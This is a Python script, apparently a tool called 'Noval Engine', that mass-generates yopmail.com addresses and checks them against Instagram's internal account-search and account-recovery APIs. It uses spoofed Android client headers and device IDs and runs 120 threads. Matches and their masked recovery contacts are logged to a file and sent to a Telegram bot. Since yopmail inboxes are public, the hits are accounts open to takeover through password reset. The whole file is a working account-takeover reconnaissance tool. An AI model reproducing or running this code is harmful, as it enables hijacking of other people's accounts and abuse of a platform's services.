import requests
from datetime import datetime
import time
import sys
import os
import random
import secrets
import uuid
import base64
import json
from threading import Thread, Lock

try:
    import httpx
    HAS_HTTPX = True
except ImportError:
    HAS_HTTPX = False

# ─────────────── COLORS ───────────────
C_CYAN   = "\033[38;5;51m"
C_PURPLE = "\033[38;5;201m"
C_GREEN  = "\033[38;5;46m"
C_RED    = "\033[38;5;196m"
C_YELLOW = "\033[38;5;226m"
C_GRAY   = "\033[38;5;240m"
C_WHITE  = "\033[1;97m"
C_BLUE   = "\033[38;5;33m"
C_ORANGE = "\033[38;5;208m"
C_PINK   = "\033[38;5;213m"
C_RESET  = "\033[0m"
C_BOLD   = "\033[1m"

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def boot_sequence():
    clear()
    print("\n")
    title = "S Y S T E M   I N I T I A L I Z I N G"
    for ch in title:
        sys.stdout.write(C_CYAN + ch + C_RESET)
        sys.stdout.flush()
        time.sleep(0.02)
    print("\n")

    steps = [
        ("Bypassing Cloudflare Protocols", C_PURPLE),
        ("Connecting to Instagram Gateway", C_BLUE),
        ("Injecting YOPmail Payloads", C_YELLOW),
        ("Engine Ready", C_GREEN),
    ]
    for step, color in steps:
        spin = ["|", "/", "-", "\\"]
        for i in range(6):
            sys.stdout.write("\r  " + C_YELLOW + spin[i % 4] + " " + color + step + C_RESET + " " * 15)
            sys.stdout.flush()
            time.sleep(0.04)
        sys.stdout.write("\r  " + C_GREEN + "[OK] " + color + step + C_RESET + " " * 15 + "\n")
        sys.stdout.flush()
        time.sleep(0.1)
    time.sleep(0.5)

SAMURAI_ART = [
    "⢀⣤⣄⡀        ⁺",
    "⣇⠈⠙⠿⣦⣀⣀⣀⣤⡴⠶⠛⢓⡄",
    "⠈⠛⠛⠛⢋⡿⠋⠻⣯⡑⠒⠛⠋",
    "⠀ ⁺⠀⢠⡟⠀⠀⠀⠘⣿⣆⠀    ⁺",
    "⠀⠀⠀⣾⡇⠀⠀⠀⠀⢸⡿   ⟡ ",
    "⠀⠀⠀⣿⣷⠀⠀⠀⠀⡼⠁ ",
    "⠀⠀⠀⢸⣿⡄⠀⠀⠀⢷⣄",
    "⟡⠀⠀⢸⣿⠃⠀⠀⠀⠀⠉⠀⠀⁺",
    "⠀⠀⠠⠞⠁"
]

def print_banner():
    clear()
    for line in SAMURAI_ART:
        print(C_PURPLE + line + C_RESET)
        time.sleep(0.01)
    time.sleep(0.1)
    print(C_CYAN + "       ━━━━━━━━━━━━━━━━━━━━━━━━━━" + C_RESET)
    print(C_WHITE + C_BOLD + "         N O V A L   E N G I N E" + C_RESET)
    print(C_CYAN + "       ━━━━━━━━━━━━━━━━━━━━━━━━━━" + C_RESET)
    print(C_GREEN + "       DEV  » " + C_WHITE + "@Senselessme " + C_GRAY + "(Noval)" + C_RESET)
    print(C_GREEN + "       VER  » " + C_WHITE + "v7.0 YOPMAIL EDITION" + C_RESET)
    print(C_CYAN + "       ━━━━━━━━━━━━━━━━━━━━━━━━━━" + C_RESET)

class NovalEngine:
    def __init__(self):
        self.session = requests.Session()

    def check_ig(self, email):
        url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
        
        device = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
        family = str(uuid.uuid4())
        android = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
        waterfall = str(uuid.uuid4())

        params_json = {
            "client_input_params": {
                "aac": "{\"aac_init_timestamp\":" + str(int(time.time())) + ",\"aacjid\":\"" + str(uuid.uuid4()) + "\",\"aaccs\":\"" + secrets.token_urlsafe(32) + "\"}",
                "flash_call_permissions_status": {"READ_PHONE_STATE": "PERMANENTLY_DENIED", "READ_CALL_LOG": "DENIED", "ANSWER_PHONE_CALLS": "DENIED"},
                "was_headers_prefill_available": 0,
                "network_bssid": None,
                "sfdid": "",
                "fetched_email_token_list": {},
                "search_query": email,
                "auth_secure_device_id": "",
                "ig_oauth_token": [],
                "cloud_trust_token": None,
                "was_headers_prefill_used": 0,
                "sso_accounts_auth_data": [],
                "encrypted_msisdn": "",
                "device_network_info": None,
                "text_input_id": "akyuf0:61",
                "zero_balance_state": None,
                "android_build_type": "release",
                "accounts_list": [],
                "is_oauth_without_permission": 0,
                "ig_android_qe_device_id": device,
                "gms_incoming_call_retriever_eligibility": "client_not_supported",
                "search_screen_type": "email_or_username",
                "is_whatsapp_installed": 1,
                "lois_settings": {"lois_token": ""},
                "ig_vetted_device_nonce": None,
                "headers_infra_flow_id": "",
                "fetched_email_list": []
            },
            "server_params": {
                "event_request_id": str(uuid.uuid4()),
                "is_from_logged_out": 0,
                "layered_homepage_experiment_group": None,
                "device_id": android,
                "login_surface": "login_home",
                "waterfall_id": waterfall,
                "INTERNAL__latency_qpl_instance_id": 6.3987980400102E13,
                "is_platform_login": 0,
                "context_data": "",
                "login_entry_point": "logged_out",
                "INTERNAL__latency_qpl_marker_id": 36707139,
                "family_device_id": family,
                "offline_experiment_group": "caa_iteration_v3_perf_ig_4",
                "access_flow_version": "pre_mt_behavior",
                "is_from_logged_in_switcher": 0,
                "qe_device_id": device
            }
        }

        payload = {
            'params': json.dumps(params_json),
            'bk_client_context': '{"bloks_version":"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b","styles_id":"instagram"}',
            'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
        }

        headers = {
            'User-Agent': "Instagram 320.0.0.34.109 Android (33/13; 420dpi; 1080x2340; samsung; SM-A546B; a54x; exynos1380; en_US; 465123678)",
            'accept-language': "en-IN, en-US",
            'x-bloks-version-id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
            'x-fb-friendly-name': "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
            'x-ig-android-id': android,
            'x-ig-app-id': "567067343352427",
            'x-ig-app-locale': "en_IN",
            'x-ig-client-endpoint': "com.bloks.www.caa.ar.search",
            'x-ig-device-id': device,
            'x-ig-family-device-id': family,
            'x-ig-timezone-offset': str(int(datetime.now().astimezone().utcoffset().total_seconds())),
            'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
            'x-pigeon-rawclienttime': str(time.time()),
            'x-pigeon-session-id': f"UFS-{uuid.uuid4()}-0",
        }

        try:
            resp = self.session.post(url, data=payload, headers=headers, timeout=6)
            text = resp.text.lower()
            if email.lower() in text or "user_id" in text or "username" in text:
                return True
            return False
        except:
            return False

    def fetch_recovery(self, query):
        if not HAS_HTTPX: return "-"
        try:
            headers = {"user-agent": "Mozilla/5.0 (Linux; Android 10; K)", "x-ig-app-id": "936619743392459"}
            with httpx.Client(http2=True, headers=headers, timeout=8) as client:
                r = client.post("https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/", data={"email_or_username": query})
                if r.status_code == 200:
                    data = r.json()
                    if data.get("status") == "ok":
                        return data.get('obfuscated_email') or data.get('contact_point') or "-"
            return "-"
        except:
            return "-"


# ─────────────── STATS & UI ───────────────
hit = 0
bad = 0
scanned = 0
taken = 0
start_time = time.time()
lock = Lock()
print_lock = Lock()
engine = NovalEngine()

CHAT_ID = ""
BOT_TOKEN = ""
CURRENT_TARGET = "Initializing..."
CURRENT_STATE = "Waiting"
FEED = []
SPIN_INDEX = 0
SPIN_FRAMES = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]

def send_tg(msg):
    if not BOT_TOKEN or not CHAT_ID:
        return
    url = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage"
    try:
        requests.post(url, json={"chat_id": CHAT_ID, "text": msg, "parse_mode": "HTML"}, timeout=8)
    except:
        pass

def get_speed():
    elapsed = time.time() - start_time
    if elapsed <= 0: return "0.0"
    return str(round(scanned / elapsed, 1))

def colored_bar(value, total, width, color):
    if total <= 0: total = 1
    filled = int((value / total) * width)
    if filled > width: filled = width
    return color + "█" * filled + C_GRAY + "░" * (width - filled) + C_RESET

def draw_ui():
    global CURRENT_TARGET, CURRENT_STATE, SPIN_INDEX
    with lock:
        with print_lock:
            SPIN_INDEX = (SPIN_INDEX + 1) % len(SPIN_FRAMES)
            spin = SPIN_FRAMES[SPIN_INDEX]
            sys.stdout.write("\033[H\033[J")

            print(C_CYAN + "  ╔══════════════════════════════════════════════╗" + C_RESET)
            print(C_CYAN + "  ║" + C_WHITE + C_BOLD + "      ⚡ N O V A L  x  Y O P M A I L ⚡       " + C_CYAN + "║" + C_RESET)
            print(C_CYAN + "  ║" + C_GRAY + "           v7.0  ·  PREMIUM EDITION          " + C_CYAN + "║" + C_RESET)
            print(C_CYAN + "  ╠══════════════════════════════════════════════╣" + C_RESET)

            hit_bar = colored_bar(hit, max(hit + bad + taken, 1), 20, C_GREEN)
            print(C_CYAN + "  ║ " + C_GREEN + "HITS " + C_WHITE + str(hit).ljust(4) + hit_bar + " " + C_CYAN + "║" + C_RESET)

            bad_bar = colored_bar(bad, max(scanned, 1), 20, C_RED)
            print(C_CYAN + "  ║ " + C_RED + "BAD  " + C_WHITE + str(bad).ljust(4) + bad_bar + " " + C_CYAN + "║" + C_RESET)

            taken_bar = colored_bar(taken, max(hit + taken, 1), 20, C_YELLOW)
            print(C_CYAN + "  ║ " + C_YELLOW + "TAKEN" + C_WHITE + str(taken).ljust(4) + taken_bar + " " + C_CYAN + "║" + C_RESET)

            print(C_CYAN + "  ╠══════════════════════════════════════════════╣" + C_RESET)
            print(C_CYAN + "  ║ " + C_BLUE + "SCAN  : " + C_WHITE + str(scanned).ljust(8) +
                  C_PURPLE + " SPEED: " + C_WHITE + get_speed() + " cc/s" + C_CYAN + "      ║" + C_RESET)
            print(C_CYAN + "  ╠══════════════════════════════════════════════╣" + C_RESET)

            print(C_CYAN + "  ║ " + C_PINK + "◉ LIVE TARGET" + C_RESET + " " * 34 + C_CYAN + "║" + C_RESET)
            print(C_CYAN + "  ║   " + C_YELLOW + spin + " " + C_WHITE + CURRENT_TARGET[:38].ljust(38) + C_CYAN + "║" + C_RESET)

            state_color = C_GRAY
            if "HIT" in CURRENT_STATE: state_color = C_GREEN
            elif "Taken" in CURRENT_STATE: state_color = C_RED
            elif "Validating" in CURRENT_STATE: state_color = C_ORANGE
            elif "Checking" in CURRENT_STATE: state_color = C_BLUE
            print(C_CYAN + "  ║   " + state_color + CURRENT_STATE[:38].ljust(38) + C_CYAN + "║" + C_RESET)

            print(C_CYAN + "  ╠══════════════════════════════════════════════╣" + C_RESET)
            print(C_CYAN + "  ║ " + C_GREEN + "◆ RECENT FEED" + C_RESET + " " * 35 + C_CYAN + "║" + C_RESET)

            for i in range(3):
                if i < len(FEED):
                    f_item, f_color = FEED[i]
                    print(C_CYAN + "  ║  " + f_color + "› " + f_item[:40].ljust(40) + C_CYAN + "║" + C_RESET)
                else:
                    print(C_CYAN + "  ║  " + C_GRAY + "› Waiting for data..." + " " * 22 + C_CYAN + "║" + C_RESET)

            print(C_CYAN + "  ╚══════════════════════════════════════════════╝" + C_RESET)
            print(C_GRAY + "     👑 Powered by " + C_WHITE + "@Senselessme" + C_GRAY + " (Noval)" + C_RESET)
            sys.stdout.flush()

# ─────────────── WORKER ───────────────
def worker():
    global hit, bad, scanned, taken, CURRENT_TARGET, CURRENT_STATE

    while True:
        prefix = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=random.randint(5, 6)))
        email = prefix + "@yopmail.com"

        CURRENT_TARGET = email
        CURRENT_STATE = "Checking Instagram API..."
        draw_ui()

        found = engine.check_ig(email)

        with lock:
            scanned += 1
            if not found:
                bad += 1

        if found:
            CURRENT_STATE = "Validating Recovery..."
            draw_ui()
            
            mask = engine.fetch_recovery(email)
            time_str = datetime.now().strftime("%d/%m/%Y %H:%M:%S")

            if mask != "-" or found:
                with lock:
                    hit += 1
                    FEED.insert(0, ("HIT: " + email, C_GREEN))
                    if len(FEED) > 3:
                        FEED.pop(0)

                CURRENT_STATE = "HIT CONFIRMED (Insta Found)"
                draw_ui()

                term_msg = (
                    "\n" + C_GREEN + "  ╔════════════════════════════════════════════╗\n" +
                    "  ║  🔥 NOVAL ENGINE - INSTA HIT FOUND         ║\n" +
                    "  ╠════════════════════════════════════════════╣\n" +
                    "  ║  📧 MAIL     : " + C_YELLOW + email.ljust(28) + C_GREEN + " ║\n" +
                    "  ║  👤 USER     : " + C_WHITE + prefix.ljust(28) + C_GREEN + " ║\n" +
                    "  ║  🌐 DOMAIN   : " + C_PURPLE + "yopmail.com".ljust(28) + C_GREEN + " ║\n" +
                    "  ║  🛡️ RECOVERY : " + C_RED + mask.ljust(28) + C_GREEN + " ║\n" +
                    "  ║  ⏰ TIME     : " + C_WHITE + time_str.ljust(28) + C_GREEN + " ║\n" +
                    "  ╚════════════════════════════════════════════╝\n" +
                    C_CYAN + "          👑 Dev: @Senselessme" + C_RESET
                )

                with print_lock:
                    print(term_msg)

                with open('yopmail_insta_hits.txt', 'a') as f:
                    f.write(email + " | " + mask + " | " + time_str + "\n")

                tg_msg = (
                    "<b>💎 NOVAL YOPMAIL ENGINE</b>  ─  <b>HIT FOUND</b>\n\n"
                    "┌─────────────────────────\n"
                    "│ 📧 <b>Mail</b>      :  <code>" + email + "</code>\n"
                    "│ 👤 <b>User</b>      :  <i>" + prefix + "</i>\n"
                    "│ 🌐 <b>Domain</b>    :  <i>yopmail.com</i>\n"
                    "│ 🛡️ <b>Recovery</b>  :  <code>" + mask + "</code>\n"
                    "│ ⏰ <b>Time</b>      :  <i>" + time_str + "</i>\n"
                    "└─────────────────────────\n\n"
                    '👑 <b>Powered by</b> <a href="https://t.me/Senselessme">@Senselessme</a>'
                )
                send_tg(tg_msg)
                time.sleep(0.5)

        time.sleep(random.uniform(0.05, 0.15))

# ─────────────── MAIN ───────────────
if __name__ == '__main__':
    boot_sequence()
    print_banner()

    print("\n" + C_CYAN + "  ╭─[" + C_WHITE + " SETUP REQUIRED " + C_CYAN + "]")
    print(C_CYAN + "  ├─►" + C_WHITE + " Enter Chat ID    : " + C_RESET, end="")
    CHAT_ID = input().strip()

    print(C_CYAN + "  ├─►" + C_WHITE + " Enter Bot Token  : " + C_RESET, end="")
    BOT_TOKEN = input().strip()

    clear()
    print_banner()

    start_msg = (
        "<b>╔══════════════════════╗\n"
        "      👑  𝐍𝐎𝐕𝐀𝐋 𝐘𝐎𝐏𝐌𝐀𝐈𝐋  👑\n"
        "         𝐯𝟕.𝟎 • 𝐏𝐑𝐄𝐌𝐈𝐔𝐌\n"
        "╚══════════════════════╝</b>\n\n"
        "<blockquote>✦ <b>STATUS</b> ─ <code>Running at Full Speed</code>\n"
        "✦ <b>TARGET</b> ── <code>@yopmail.com (Instagram)</code>\n"
        '✦ <b>DEV</b> ─── <a href="https://t.me/Senselessme">@Senselessme</a></blockquote>\n\n'
        "<b>━━━━━━━━━━━━━━━━━━━━━━</b>"
    )
    send_tg(start_msg)

    print("\n\n" + C_GREEN + "  [✓] Engine Started Successfully! Hits will be sent to Telegram." + C_RESET + "\n")
    time.sleep(1)

    for _ in range(120):
        Thread(target=worker, daemon=True).start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n" + C_RED + "  [✖] Engine stopped by user." + C_RESET)